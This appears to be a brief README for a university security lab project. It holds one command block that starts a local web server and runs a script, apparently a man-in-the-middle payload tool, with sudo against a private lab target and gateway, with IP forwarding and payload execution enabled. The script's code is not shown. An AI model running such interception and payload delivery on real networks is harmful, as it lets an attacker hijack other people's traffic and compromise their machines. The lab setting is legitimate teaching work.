# 695-ET-Project-C
N/A

todo: screenshots plus commands.
```py
(
python3 -m http.server 8080 --bind 10.0.9.3 &
server=$!
trap 'kill "$server" 2>/dev/null' EXIT

sudo python3 lab_mitm_payload.py \
--target 10.0.9.4 \
--gateway 10.0.9.1 \
--interface eth0 \
--cidr 10.0.9.0/24 \
--duration 120 \
--execute \
--i-have-authorization \
--enable-forwarding \
--show-payloads
)

```
